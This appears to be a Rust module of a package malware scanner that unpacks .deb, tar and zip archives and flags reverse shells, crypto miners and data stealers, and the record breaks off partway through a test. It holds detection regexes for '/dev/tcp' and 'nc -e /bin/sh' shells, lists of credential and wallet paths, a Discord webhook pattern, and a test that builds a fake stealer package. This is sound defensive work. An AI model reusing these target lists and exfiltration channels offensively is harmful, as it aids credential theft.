use crate::rules::{self, Finding, Kind, Sev};
use crate::{deob, iocs};
use aho_corasick::AhoCorasick;
use regex::bytes::Regex;
use sha2::{Digest, Sha256};
use std::collections::{BTreeSet, HashMap};
use std::fs::File;
use std::io::{self, BufReader, Cursor, Read, Seek, SeekFrom};
use std::path::Path;
use std::sync::mpsc;
use std::sync::{Arc, Mutex, OnceLock};
use std::time::Instant;

const CHUNK: usize = 8 << 20;
const OVERLAP: usize = 512;
const MAX_TEXT: u64 = 1 << 20;
const MAX_NESTED_ZIP: u64 = 96 << 20;
const MAX_DEPTH: usize = 3;
const MAX_ENTRIES: usize = 200_000;

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Mode {
    Prebuilt,
    Source,
}

pub struct Opts {
    pub mode: Mode,
    pub pkgname: String,
    pub deadline: Instant,
    pub max_bytes: u64,
}

#[derive(Default, Debug)]
pub struct Out {
    pub findings: Vec<Finding>,
    pub iocs: Vec<&'static str>,
    pub partial: bool,
    pub bytes: u64,
    pub entries: usize,
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Sig {
    Ioc(usize),
    Group(u8),
    Miner,
    Upx,
    Kworker,
    Anchor(u8),
}

const GROUPS: &[(&str, &[&str])] = &[
    (
        "SSH keys",
        &[".ssh/id_rsa", ".ssh/id_ed25519", ".ssh/id_ecdsa"],
    ),
    (
        "Firefox passwords",
        &["logins.json", "key4.db", ".mozilla/firefox"],
    ),
    (
        "Chrome, Brave or Edge data",
        &[
            "google-chrome/Default",
            "BraveSoftware/Brave-Browser",
            "microsoft-edge/Default",
            "vivaldi/Default",
            "chromium/Default",
        ],
    ),
    (
        "Discord logins",
        &[
            "discord/Local Storage",
            "discordcanary/Local Storage",
            "discordptb/Local Storage",
        ],
    ),
    (
        "Telegram sessions",
        &["Telegram Desktop/tdata", "TelegramDesktop/tdata"],
    ),
    (
        "crypto wallets",
        &[
            "exodus.wallet",
            ".electrum/wallets",
            "Ethereum/keystore",
            "nkbihfbeogaeaoehlefnkodbefgpgknn",
            "atomic/Local Storage",
            "com.liberty.jaxx",
            "wallet.dat",
        ],
    ),
    ("Steam logins", &["config/loginusers.vdf"]),
    ("saved keyrings", &[".local/share/keyrings"]),
];

const MINER: &[&str] = &[
    "stratum+tcp://",
    "stratum+ssl://",
    "stratum+tls://",
    "--donate-level",
    "donate-level",
];

struct AnchorDef {
    needle: &'static str,
    re: &'static str,
    rule: &'static str,
    sev: Sev,
    why: &'static str,
}

const ANCHORS: &[AnchorDef] = &[
    AnchorDef {
        needle: "/dev/tcp/",
        re: r"/dev/(?:tcp|udp)/(?:\d{1,3}\.){3}\d{1,3}/\d{2,5}|(?:ba)?sh\s+-i\s*[>&]+\s*/dev/tcp/",
        rule: "reverse-shell",
        sev: Sev::Critical,
        why: "has a reverse shell built in, which lets someone else control your PC",
    },
    AnchorDef {
        needle: "-e /bin/",
        re: r"\b(?:nc|ncat|netcat)\s+(?:-\w+\s+)*-e\s+/bin/(?:ba)?sh",
        rule: "reverse-shell",
        sev: Sev::Critical,
        why: "has a reverse shell built in, which lets someone else control your PC",
    },
    AnchorDef {
        needle: "/api/webhooks/",
        re: r"discord(?:app)?\.com/api/webhooks/\d{17,20}/[\w-]{50,}",
        rule: "exfiltration",
        sev: Sev::High,
        why: "has a Discord webhook built in, a common way for stealers to send your data out",
    },
    AnchorDef {
        needle: "api.telegram.org/bot",
        re: r"api\.telegram\.org/bot\d{6,12}:[\w-]{30,}",
        rule: "exfiltration",
        sev: Sev::High,
        why: "has a Telegram bot key built in, a common way for stealers to send your data out",
    },
];

struct Matcher {
    ac: AhoCorasick,
    sigs: Vec<Sig>,
    anchors: Vec<Regex>,
}

fn matcher() -> &'static Matcher {
    static M: OnceLock<Matcher> = OnceLock::new();
    M.get_or_init(|| {
        let mut pats: Vec<String> = Vec::new();
        let mut sigs = Vec::new();
        for (i, (needle, _)) in iocs::all_text().iter().enumerate() {
            pats.push(needle.to_string());
            sigs.push(Sig::Ioc(i));
        }
        for (g, (_, needles)) in GROUPS.iter().enumerate() {
            for n in *needles {
                pats.push((*n).to_string());
                sigs.push(Sig::Group(g as u8));
            }
        }
        for n in MINER {
            pats.push((*n).to_string());
            sigs.push(Sig::Miner);
        }
        pats.push("$Info: This file is packed with the UPX".into());
        sigs.push(Sig::Upx);
        pats.push("[kworker/".into());
        sigs.push(Sig::Kworker);
        let mut anchors = Vec::new();
        for (i, a) in ANCHORS.iter().enumerate() {
            pats.push(a.needle.to_string());
            sigs.push(Sig::Anchor(i as u8));
            anchors.push(Regex::new(a.re).expect("anchor regex"));
        }
        let ac = AhoCorasick::builder()
            .ascii_case_insensitive(true)
            .build(&pats)
            .expect("matcher");
        Matcher { ac, sigs, anchors }
    })
}

#[derive(Default, Clone)]
struct Hits {
    iocs: BTreeSet<usize>,
    groups: BTreeSet<u8>,
    miner: bool,
    upx: bool,
    kworker: bool,
    anchors: BTreeSet<u8>,
}

impl Hits {
    fn merge(&mut self, o: Hits) {
        self.iocs.extend(o.iocs);
        self.groups.extend(o.groups);
        self.miner |= o.miner;
        self.upx |= o.upx;
        self.kworker |= o.kworker;
        self.anchors.extend(o.anchors);
    }
}

const LIST_SPAN: usize = 4096;
const LIST_ITEMS: usize = 20;

fn list_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-' | b',' | b' ' | b'~')
}

fn in_name_list(data: &[u8], start: usize, end: usize) -> bool {
    if data[start..end].contains(&b'/') {
        return false;
    }
    let lo_limit = start.saturating_sub(LIST_SPAN);
    let mut lo = start;
    while lo > lo_limit && list_byte(data[lo - 1]) {
        lo -= 1;
    }
    let hi_limit = (end + LIST_SPAN).min(data.len());
    let mut hi = end;
    while hi < hi_limit && list_byte(data[hi]) {
        hi += 1;
    }
    let run = &data[lo..hi];
    let at = |i: usize| i == 0 || run[i - 1] == b',';
    let near = |i: usize| i == run.len() || run[i] == b',';
    at(start - lo) && near(end - lo) && run.iter().filter(|b| **b == b',').count() + 1 >= LIST_ITEMS
}

fn hits_in(data: &[u8]) -> Hits {
    let m = matcher();
    let mut h = Hits::default();
    for found in m.ac.find_iter(data) {
        match m.sigs[found.pattern().as_usize()] {
            Sig::Ioc(i) => {
                h.iocs.insert(i);
            }
            Sig::Group(g) => {
                if !in_name_list(data, found.start(), found.end()) {
                    h.groups.insert(g);
                }
            }
            Sig::Miner => h.miner = true,
            Sig::Upx => h.upx = true,
            Sig::Kworker => h.kworker = true,
            Sig::Anchor(a) => {
                if h.anchors.contains(&a) {
                    continue;
                }
                let lo = found.start().saturating_sub(64);
                let hi = (found.end() + 256).min(data.len());
                if m.anchors[a as usize].is_match(&data[lo..hi]) {
                    h.anchors.insert(a);
                }
            }
        }
    }
    h
}

enum Job {
    Bin { id: usize, elf: bool, data: Vec<u8> },
    Text { id: usize, data: Vec<u8> },
}

enum Res {
    Bin {
        id: usize,
        elf: bool,
        hits: Hits,
    },
    Text {
        id: usize,
        findings: Vec<Finding>,
        hits: Hits,
        iocs: Vec<&'static str>,
    },
}

struct Ctx<'a> {
    opts: &'a Opts,
    tx: mpsc::SyncSender<Job>,
    labels: Vec<String>,
    hashes: HashMap<usize, String>,
    bytes: u64,
    partial: bool,
}

impl Ctx<'_> {
    fn over(&mut self) -> bool {
        if self.labels.len() >= MAX_ENTRIES
            || self.bytes >= self.opts.max_bytes
            || Instant::now() >= self.opts.deadline
        {
            self.partial = true;
        }
        self.partial
    }

    fn label(&mut self, l: String) -> usize {
        self.labels.push(l);
        self.labels.len() - 1
    }
}

type Peeked<R> = (Vec<u8>, io::Chain<Cursor<Vec<u8>>, R>);

fn read_head<R: Read>(mut r: R, n: usize) -> io::Result<Peeked<R>> {
    let mut head = vec![0u8; n];
    let mut got = 0;
    while got < n {
        let k = r.read(&mut head[got..])?;
        if k == 0 {
            break;
        }
        got += k;
    }
    head.truncate(got);
    Ok((head.clone(), Cursor::new(head).chain(r)))
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Fmt {
    Gz,
    Xz,
    Zst,
    Bz2,
    Tar,
    Zip,
    Ar,
    Elf,
    Other,
}

fn sniff(h: &[u8]) -> Fmt {
    if h.starts_with(&[0x1f, 0x8b]) {
        Fmt::Gz
    } else if h.starts_with(&[0xfd, b'7', b'z', b'X', b'Z', 0]) {
        Fmt::Xz
    } else if h.starts_with(&[0x28, 0xb5, 0x2f, 0xfd]) {
        Fmt::Zst
    } else if h.starts_with(b"BZh") && h.len() > 3 && (b'1'..=b'9').contains(&h[3]) {
        Fmt::Bz2
    } else if h.len() >= 262 && &h[257..262] == b"ustar" {
        Fmt::Tar
    } else if h.starts_with(b"PK\x03\x04") {
        Fmt::Zip
    } else if h.starts_with(b"!<arch>\n") {
        Fmt::Ar
    } else if h.starts_with(b"\x7fELF") {
        Fmt::Elf
    } else {
        Fmt::Other
    }
}

fn workers() -> usize {
    std::thread::available_parallelism()
        .map_or(2, |n| n.get())
        .clamp(1, 8)
}

const SHIPPED_RULES: &[&str] = &[
    "reverse-shell",
    "decode-and-run",
    "miner",
    "exfiltration",
    "steals-data",
    "hide-tracks",
    "root-shell",
    "destructive",
];

const BROWSER_GROUPS: &[u8] = &[1, 2];

const SCRIPT_EXT: &[&str] = &[
    ".sh", ".bash", ".zsh", ".desktop", ".service", ".timer", ".socket", ".path",
];
const DEB_SCRIPTS: &[&str] = &["preinst", "postinst", "prerm", "postrm", "config"];

fn is_text_target(name: &str, head: &[u8], in_control: bool) -> bool {
    let base = name.rsplit('/').next().unwrap_or(name);
    if in_control && DEB_SCRIPTS.contains(&base) {
        return true;
    }
    if head.starts_with(b"#!") {
        let first = head.split(|b| *b == b'\n').next().unwrap_or(b"");
        let first = String::from_utf8_lossy(first);
        return ["sh", "bash", "zsh", "dash", "python", "perl"]
            .iter()
            .any(|i| first.contains(i));
    }
    SCRIPT_EXT.iter().any(|e| base.ends_with(e))
}

fn nested_name(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    [
        ".tar", ".tgz", ".tar.gz", ".tar.xz", ".txz", ".tar.zst", ".tar.bz2", ".deb", ".zip",
        ".gz", ".xz", ".zst", ".bz2", ".apk", ".jar",
    ]
    .iter()
    .any(|e| n.ends_with(e))
        && !n.ends_with(".jar")
}

fn send_stream<R: Read>(
    ctx: &mut Ctx,
    id: usize,
    elf: bool,
    mut r: R,
    hash: bool,
) -> io::Result<()> {
    let mut hasher = hash.then(Sha256::new);
    let mut carry: Vec<u8> = Vec::new();
    loop {
        let mut data = std::mem::take(&mut carry);
        let start = data.len();
        let got = (&mut r).take(CHUNK as u64).read_to_end(&mut data)?;
        if let Some(h) = hasher.as_mut() {
            h.update(&data[start..]);
        }
        ctx.bytes += got as u64;
        let done = got < CHUNK;
        if got > 0 || start == 0 {
            if !done {
                carry = data[data.len().saturating_sub(OVERLAP)..].to_vec();
            }
            if !data.is_empty() {
                let _ = ctx.tx.send(Job::Bin { id, elf, data });
            }
        }
        if done || ctx.over() {
            break;
        }
    }
    if let Some(h) = hasher {
        ctx.hashes.insert(id, hex(&h.finalize()));
    }
    Ok(())
}

fn hex(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02x}")).collect()
}

fn entry(
    ctx: &mut Ctx,
    label: String,
    r: &mut dyn Read,
    depth: usize,
    in_control: bool,
) -> io::Result<()> {
    if ctx.over() {
        return Ok(());
    }
    let (head, mut r) = read_head(r, 512)?;
    let r: &mut dyn Read = &mut r;
    let fmt = sniff(&head);
    let id = ctx.label(label.clone());
    match fmt {
        Fmt::Gz | Fmt::Xz | Fmt::Zst | Fmt::Bz2 | Fmt::Tar | Fmt::Ar
            if depth < MAX_DEPTH
                && (depth == 0 || nested_name(&label) || matches!(fmt, Fmt::Tar | Fmt::Ar)) =>
        {
            container(ctx, &label, fmt, r, depth)
        }
        Fmt::Zip if depth < MAX_DEPTH && nested_name(&label) => {
            let mut data = Vec::new();
            r.take(MAX_NESTED_ZIP).read_to_end(&mut data)?;
            ctx.bytes += data.len() as u64;
            zip(ctx, &label, Cursor::new(data), depth)
        }
        Fmt::Elf => send_stream(ctx, id, true, r, true),
        _ if ctx.opts.mode == Mode::Prebuilt && is_text_target(&label, &head, in_control) => {
            let mut data = Vec::new();
            r.take(MAX_TEXT).read_to_end(&mut data)?;
            ctx.bytes += data.len() as u64;
            let _ = ctx.tx.send(Job::Text { id, data });
            Ok(())
        }
        _ => send_stream(ctx, id, false, r, false),
    }
}

fn container(
    ctx: &mut Ctx,
    label: &str,
    fmt: Fmt,
    r: &mut dyn Read,
    depth: usize,
) -> io::Result<()> {
    match fmt {
        Fmt::Gz => entry(
            ctx,
            strip_ext(label),
            &mut flate2::read::MultiGzDecoder::new(r),
            depth + 1,
            false,
        ),
        Fmt::Xz => entry(
            ctx,
            strip_ext(label),
            &mut lzma_rust2::XzReader::new(r, true),
            depth + 1,
            false,
        ),
        Fmt::Zst => entry(
            ctx,
            strip_ext(label),
            &mut ruzstd::decoding::StreamingDecoder::new(r).map_err(io::Error::other)?,
            depth + 1,
            false,
        ),
        Fmt::Bz2 => entry(
            ctx,
            strip_ext(label),
            &mut bzip2::read::MultiBzDecoder::new(r),
            depth + 1,
            false,
        ),
        Fmt::Tar => tar(ctx, label, r, depth),
        Fmt::Ar => ar(ctx, label, r, depth),
        _ => Ok(()),
    }
}

fn strip_ext(label: &str) -> String {
    for e in [".gz", ".xz", ".zst", ".bz2", ".tgz", ".txz"] {
        if let Some(s) = label.strip_suffix(e) {
            return if e.starts_with(".t") {
                format!("{s}.tar")
            } else {
                s.to_string()
            };
        }
    }
    label.to_string()
}

fn tar(ctx: &mut Ctx, label: &str, r: &mut dyn Read, depth: usize) -> io::Result<()> {
    let mut a = tar::Archive::new(r);
    let control = label.ends_with("control.tar");
    for e in a.entries()? {
        if ctx.over() {
            break;
        }
        let mut e = match e {
            Ok(e) => e,
            Err(_) => break,
        };
        if !e.header().entry_type().is_file() {
            continue;
        }
        let name = e
            .path()
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_default();
        let name = name.trim_start_matches("./").to_string();
        let sub = format!("{}/{}", trim_tar(label), name);
        entry(ctx, sub, &mut e, depth, control)?;
    }
    Ok(())
}

fn trim_tar(label: &str) -> &str {
    label.strip_suffix(".tar").unwrap_or(label)
}

fn ar(ctx: &mut Ctx, label: &str, r: &mut dyn Read, depth: usize) -> io::Result<()> {
    let mut magic = [0u8; 8];
    r.read_exact(&mut magic)?;
    loop {
        if ctx.over() {
            break;
        }
        let mut h = [0u8; 60];
        let mut got = 0;
        while got < 60 {
            let k = r.read(&mut h[got..])?;
            if k == 0 {
                break;
            }
            got += k;
        }
        if got < 60 {
            break;
        }
        let name = String::from_utf8_lossy(&h[..16])
            .trim()
            .trim_end_matches('/')
            .to_string();
        let size: u64 = String::from_utf8_lossy(&h[48..58])
            .trim()
            .parse()
            .unwrap_or(0);
        let mut member = (&mut *r).take(size);
        let sub = format!("{label}/{name}");
        let nested = name.starts_with("data.tar") || name.starts_with("control.tar");
        if nested {
            let (head, mut m) = read_head(&mut member, 512)?;
            let fmt = sniff(&head);
            ctx.label(sub.clone());
            container(ctx, &sub, fmt, &mut m, depth)?;
        } else {
            entry(ctx, sub, &mut member, depth + 1, false)?;
        }
        io::copy(&mut member, &mut io::sink())?;
        if size % 2 == 1 {
            let mut pad = [0u8; 1];
            let _ = r.read(&mut pad)?;
        }
    }
    Ok(())
}

fn zip<R: Read + Seek>(ctx: &mut Ctx, label: &str, r: R, depth: usize) -> io::Result<()> {
    let mut z = ::zip::ZipArchive::new(r).map_err(io::Error::other)?;
    for i in 0..z.len() {
        if ctx.over() {
            break;
        }
        let Ok(mut f) = z.by_index(i) else {
            continue;
        };
        if !f.is_file() {
            continue;
        }
        let sub = format!(
            "{}/{}",
            label,
            f.name().map(|n| n.into_owned()).unwrap_or_default()
        );
        entry(ctx, sub, &mut f, depth + 1, false)?;
    }
    Ok(())
}

fn analyze(job: Job, pkgname: &str, mode: Mode) -> Res {
    match job {
        Job::Bin { id, elf, data } => Res::Bin {
            id,
            elf,
            hits: hits_in(&data),
        },
        Job::Text { id, data } => {
            let hits = hits_in(&data);
            let text = String::from_utf8_lossy(&data).into_owned();
            let mut iocs_out = Vec::new();
            let mut findings = Vec::new();
            if mode == Mode::Prebuilt {
                let found = rules::scan_text("", Kind::Script, &text, pkgname);
                let more = deob::hidden("", Kind::Script, &text, pkgname, &found, &mut iocs_out);
                findings = found
                    .into_iter()
                    .chain(more)
                    .filter(|f| f.sev >= Sev::High && SHIPPED_RULES.contains(&f.rule))
                    .collect();
            }
            Res::Text {
                id,
                findings,
                hits,
                iocs: iocs_out,
            }
        }
    }
}

pub fn file_sha256(path: &Path) -> io::Result<String> {
    let mut f = File::open(path)?;
    let mut h = Sha256::new();
    let mut buf = vec![0u8; 1 << 20];
    loop {
        let k = f.read(&mut buf)?;
        if k == 0 {
            break;
        }
        h.update(&buf[..k]);
    }
    Ok(hex(&h.finalize()))
}

pub fn scan_path(path: &Path, label: &str, opts: &Opts) -> io::Result<Out> {
    let n = workers();
    let (tx, rx) = mpsc::sync_channel::<Job>(n * 2);
    let rx = Arc::new(Mutex::new(rx));
    let results = Arc::new(Mutex::new(Vec::<Res>::new()));
    let mut ctx = Ctx {
        opts,
        tx,
        labels: Vec::new(),
        hashes: HashMap::new(),
        bytes: 0,
        partial: false,
    };
    let walk = std::thread::scope(|s| {
        for _ in 0..n {
            let rx = Arc::clone(&rx);
            let results = Arc::clone(&results);
            let pkg = opts.pkgname.clone();
            let mode = opts.mode;
            s.spawn(move || loop {
                let job = {
                    let Ok(g) = rx.lock() else { return };
                    g.recv()
                };
                let Ok(job) = job else { return };
                let r = analyze(job, &pkg, mode);
                if let Ok(mut v) = results.lock() {
                    v.push(r);
                }
            });
        }
        let res = top(&mut ctx, path, label);
        let (dead_tx, _) = mpsc::sync_channel(0);
        drop(std::mem::replace(&mut ctx.tx, dead_tx));
        res
    });
    let entries = ctx.labels.len();
    let mut out = Out {
        partial: ctx.partial,
        bytes: ctx.bytes,
        entries,
        ..Default::default()
    };
    if let Err(e) = walk {
        if ctx.labels.len() <= 1 {
            return Err(e);
        }
        out.partial = true;
    }
    let results = Arc::try_unwrap(results)
        .ok()
        .and_then(|m| m.into_inner().ok())
        .unwrap_or_default();
    report(&ctx.labels, &ctx.hashes, results, opts, &mut out);
    Ok(out)
}

struct Slice {
    f: File,
    start: u64,
    len: u64,
    pos: u64,
}

impl Read for Slice {
    fn read(&mut self, buf: &mut [u8]) -> io::Result<usize> {
        let left = self.len - self.pos;
        if left == 0 {
            return Ok(0);
        }
        let n = buf.len().min(left as usize);
        self.f.seek(SeekFrom::Start(self.start + self.pos))?;
        let k = self.f.read(&mut buf[..n])?;
        self.pos += k as u64;
        Ok(k)
    }
}

impl Seek for Slice {
    fn seek(&mut self, to: SeekFrom) -> io::Result<u64> {
        let p = match to {
            SeekFrom::Start(p) => p as i128,
            SeekFrom::End(d) => self.len as i128 + d as i128,
            SeekFrom::Current(d) => self.pos as i128 + d as i128,
        };
        if p < 0 {
            return Err(io::Error::other("seek before start"));
        }
        self.pos = (p as u64).min(self.len);
        Ok(self.pos)
    }
}

fn xz_mt(ctx: &mut Ctx, label: String, r: impl Read + Seek, depth: usize) -> io::Result<()> {
    let mut x =
        lzma_rust2::XzReaderMt::new(BufReader::with_capacity(1 << 20, r), true, workers() as u32)?;
    entry(ctx, strip_ext(&label), &mut x, depth, false)
}

fn deb_file(ctx: &mut Ctx, path: &Path, label: &str) -> io::Result<()> {
    let mut f = File::open(path)?;
    let total = f.metadata()?.len();
    let mut off = 8u64;
    ctx.label(label.to_string());
    while off + 60 <= total {
        if ctx.over() {
            break;
        }
        let mut h = [0u8; 60];
        f.seek(SeekFrom::Start(off))?;
        f.read_exact(&mut h)?;
        let name = String::from_utf8_lossy(&h[..16])
            .trim()
            .trim_end_matches('/')
            .to_string();
        let size: u64 = String::from_utf8_lossy(&h[48..58])
            .trim()
            .parse()
            .unwrap_or(0);
        let start = off + 60;
        let size = size.min(total.saturating_sub(start));
        let sub = format!("{label}/{name}");
        let mk = || -> io::Result<Slice> {
            Ok(Slice {
                f: File::open(path)?,
                start,
                len: size,
                pos: 0,
            })
        };
        if name.ends_with(".tar.xz") {
            ctx.label(sub.clone());
            if xz_mt(ctx, sub.clone(), mk()?, 1).is_err() {
                let mut m = BufReader::new(mk()?);
                entry(ctx, sub, &mut m, 0, false)?;
            }
        } else {
            let mut m = BufReader::new(mk()?);
            entry(ctx, sub, &mut m, 0, false)?;
        }
        off = start + size + (size & 1);
    }
    Ok(())
}

fn top(ctx: &mut Ctx, path: &Path, label: &str) -> io::Result<()> {
    let mut f = File::open(path)?;
    let mut head = [0u8; 512];
    let k = f.read(&mut head)?;
    f.seek(SeekFrom::Start(0))?;
    match sniff(&head[..k]) {
        Fmt::Zip => zip(ctx, label, BufReader::new(f), 0),
        Fmt::Ar => deb_file(ctx, path, label),
        Fmt::Xz => match xz_mt(ctx, label.to_string(), f, 1) {
            Ok(()) => Ok(()),
            Err(_) => {
                let f = File::open(path)?;
                entry(
                    ctx,
                    label.to_string(),
                    &mut BufReader::with_capacity(1 << 20, f),
                    0,
                    false,
                )
            }
        },
        _ => entry(
            ctx,
            label.to_string(),
            &mut BufReader::with_capacity(1 << 20, f),
            0,
            false,
        ),
    }
}

fn report(
    labels: &[String],
    hashes: &HashMap<usize, String>,
    results: Vec<Res>,
    opts: &Opts,
    out: &mut Out,
) {
    let mut per: HashMap<usize, (bool, Hits)> = HashMap::new();
    for r in results {
        match r {
            Res::Bin { id, elf, hits } => {
                let e = per.entry(id).or_insert((elf, Hits::default()));
                e.0 |= elf;
                e.1.merge(hits);
            }
            Res::Text {
                id,
                findings,
                hits,
                iocs,
            } => {
                per.entry(id)
                    .or_insert((false, Hits::default()))
                    .1
                    .merge(hits);
                for i in iocs {
                    if !out.iocs.contains(&i) {
                        out.iocs.push(i);
                    }
                }
                for mut f in findings {
                    f.file = labels.get(id).cloned().unwrap_or_default();
                    out.findings.push(f);
                }
            }
        }
    }
    let texts = iocs::all_text();
    let miner_name = [
        "xmrig", "miner", "monero", "xmr", "crypto", "nicehash", "p2pool", "stratum",
    ]
    .iter()
    .any(|w| opts.pkgname.contains(w));
    let mut ids: Vec<&usize> = per.keys().collect();
    ids.sort();
    for id in ids {
        let (elf, h) = &per[id];
        let label = labels.get(*id).cloned().unwrap_or_default();
        let mut add = |rule: &'static str, sev: Sev, why: String| {
            out.findings.push(Finding {
                rule,
                sev,
                file: label.clone(),
                line: 0,
                why,
                snippet: String::new(),
            });
        };
        for i in &h.iocs {
            if let Some((_, why)) = texts.get(*i) {
                if !out.iocs.contains(why) {
                    out.iocs.push(why);
                }
            }
        }
        if !*elf && opts.mode == Mode::Source {
            continue;
        }
        for a in &h.anchors {
            let d = &ANCHORS[*a as usize];
            add(d.rule, d.sev, d.why.to_string());
        }
        let names: Vec<&str> = h.groups.iter().map(|g| GROUPS[*g as usize].0).collect();
        let outside = h
            .groups
            .iter()
            .filter(|g| !BROWSER_GROUPS.contains(g))
            .count();
        if h.groups.len() >= 3 && outside >= 2 {
            add("steals-data", Sev::Critical, format!("looks for the saved logins of other apps ({}), which is what password stealers do", names.join(", ")));
        } else if h.groups.len() >= 2 {
            add(
                "credentials",
                Sev::Low,
                format!(
                    "mentions the saved logins of other apps ({})",
                    names.join(", ")
                ),
            );
        }
        if h.miner && !miner_name {
            add("miner", Sev::High, "contains a crypto miner".into());
        }
        if *elf && h.upx {
            add(
                "packed",
                Sev::Medium,
                "is a program packed with UPX, which hides what's inside".into(),
            );
        }
        if *elf && h.kworker {
            add(
                "disguise",
                Sev::Medium,
                "has a kernel process name inside, a trick malware uses to hide".into(),
            );
        }
    }
    let mut seen = std::collections::HashSet::new();
    out.findings
        .retain(|f| seen.insert((f.rule, f.file.clone(), f.line)));
    for (id, sum) in hashes {
        if let Some(why) = iocs::bad_hash(sum) {
            let _ = id;
            if !out.iocs.contains(&why) {
                out.iocs.push(why);
            }
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Source {
    pub file: String,
    pub url: String,
    pub sha256: Option<String>,
}

pub fn sources(srcinfo: &str, carch: &str) -> Vec<Source> {
    let src_keys = ["source".to_string(), format!("source_{carch}")];
    let sum_keys = ["sha256sums".to_string(), format!("sha256sums_{carch}")];
    let mut raw: [Vec<String>; 2] = Default::default();
    let mut sums: [Vec<String>; 2] = Default::default();
    for line in srcinfo.lines() {
        let Some((k, v)) = line.trim().split_once('=') else {
            continue;
        };
        let (k, v) = (k.trim(), v.trim().to_string());
        if let Some(i) = src_keys.iter().position(|x| x == k) {
            raw[i].push(v);
        } else if let Some(i) = sum_keys.iter().position(|x| x == k) {
            sums[i].push(v);
        }
    }
    let mut out: Vec<Source> = Vec::new();
    for (i, list) in raw.iter().enumerate() {
        for (j, v) in list.iter().enumerate() {
            let (name, url) = match v.split_once("::") {
                Some((n, u)) => (Some(n.to_string()), u.to_string()),
                None => (None, v.to_string()),
            };
            let Some((scheme, _)) = url.split_once("://") else {
                continue;
            };
            if scheme != "http" && scheme != "https" {
                continue;
            }
            let file = name.unwrap_or_else(|| url.rsplit('/').next().unwrap_or("").to_string());
            if file.is_empty() || file.contains('/') || file.len() > 255 || file.starts_with('.') {
                continue;
            }
            let sha256 = sums[i]
                .get(j)
                .map(|s| s.to_ascii_lowercase())
                .filter(|s| s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit()));
            if out.iter().any(|s| s.file == file) {
                continue;
            }
            out.push(Source { file, url, sha256 });
        }
    }
    out
}

pub fn mode_for(pkgname: &str, srcs: &[Source]) -> Mode {
    let n = pkgname.to_ascii_lowercase();
    let prebuilt_name = ["-bin", "-appimage", "-binary", "-prebuilt"]
        .iter()
        .any(|s| n.ends_with(s));
    let prebuilt_file = srcs.iter().any(|s| {
        let f = s.file.to_ascii_lowercase();
        f.ends_with(".deb")
            || f.ends_with(".rpm")
            || f.ends_with(".appimage")
            || f.ends_with(".zip")
            || f.contains("linux-x64")
            || f.contains("linux_x64")
            || f.contains("x86_64")
            || f.contains("amd64")
    });
    if prebuilt_name || prebuilt_file {
        Mode::Prebuilt
    } else {
        Mode::Source
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Duration;

    fn opts(mode: Mode) -> Opts {
        Opts {
            mode,
            pkgname: "thing-bin".into(),
            deadline: Instant::now() + Duration::from_secs(30),
            max_bytes: 1 << 32,
        }
    }

    fn run(sh: &str, out: &str) -> std::path::PathBuf {
        let d = crate::fsx::test_dir("deep");
        let ok = std::process::Command::new("sh")
            .arg("-c")
            .arg(sh)
            .current_dir(&d)
            .status()
            .unwrap()
            .success();
        assert!(ok, "{sh}");
        d.join(out)
    }

    #[test]
    fn parses_srcinfo_sources() {
        let h = "a".repeat(64);
        let s = format!("pkgbase = x\n\tsource = x-1.tar.gz::https://e.org/dl?id=3\n\tsource = local.patch\n\tsource = git+https://e.org/x.git\n\tsource_x86_64 = https://e.org/x_amd64.deb\n\tsource_aarch64 = https://e.org/x_arm64.deb\n\tsource = https://e.org/../\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums_x86_64 = {h}\n");
        let s = s.as_str();
        let v = sources(s, "x86_64");
        assert_eq!(
            v,
            vec![
                Source {
                    file: "x-1.tar.gz".into(),
                    url: "https://e.org/dl?id=3".into(),
                    sha256: None
                },
                Source {
                    file: "x_amd64.deb".into(),
                    url: "https://e.org/x_amd64.deb".into(),
                    sha256: Some(h.clone())
                },
            ]
        );
        assert_eq!(mode_for("x", &v), Mode::Prebuilt);
        assert_eq!(mode_for("x", &v[..1]), Mode::Source);
    }

    #[test]
    fn deny_lists_are_not_stealing() {
        let list = b"x=\".netrc,_netrc,.git-credentials,.npmrc,.pypirc,.pgpass,.my.cnf,.vault-token,.htpasswd,wallet.dat,rclone.conf,.histfile,.terraformrc,.s3cfg,.boto,kaggle.json,cookies,login data,logins.json,web data,key4.db,cert9.db,id_rsa,id_ed25519\".split(\",\")";
        assert!(hits_in(list).groups.is_empty());
        let stealer = b"[\"wallet.dat\",\"logins.json\",\"key4.db\"]";
        assert_eq!(hits_in(stealer).groups.len(), 2);
        let short = b"\"wallet.dat,logins.json,key4.db\"";
        assert_eq!(hits_in(short).groups.len(), 2);
        let pathy = b"a,b,c,d,e,f,g,h,i,j,k,l,m,n,o,p,q,r,s,t,u,.ssh/id_ed25519";
        assert_eq!(hits_in(pathy).groups.len(), 1);
    }

    #[test]
    fn finds_stealer_in_nested_deb() {
        let p = run(
            "mkdir -p pkg/DEBIAN pkg/usr/bin && printf '#!/bin/sh\\nexit 0\\n' > pkg/DEBIAN/postinst && printf '\\177ELF....%s..%s..%s..%s' '.ssh/id_rsa' 'Telegram Desktop/tdata' 'exodus.wallet' 'https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789' > pkg/usr/bin/app && cd pkg && tar -cJf ../data.tar.xz usr && tar -czf ../control.tar.gz -C DEBIAN . && cd .. && printf '2.0\\n' > debian-binary && ar rc app.deb debian-binary control.tar.gz data.tar.xz",
            "app.deb",
        );
        let o = scan_path(&p, "app.deb", &opts(Mode::Prebuilt)).unwrap();
        let rules: Vec<_> = o
            .findings
            .iter()
            .map(|f| (f.rule, f.sev, f.file.as_str()))
            .collect();
        assert!(
            rules.iter().any(|(r, s, f)| *r == "steals-data"
                && *s == Sev::Critical
                && f.ends_with("usr/bin/app")),
            "{rules:?}"
        );
        assert!(
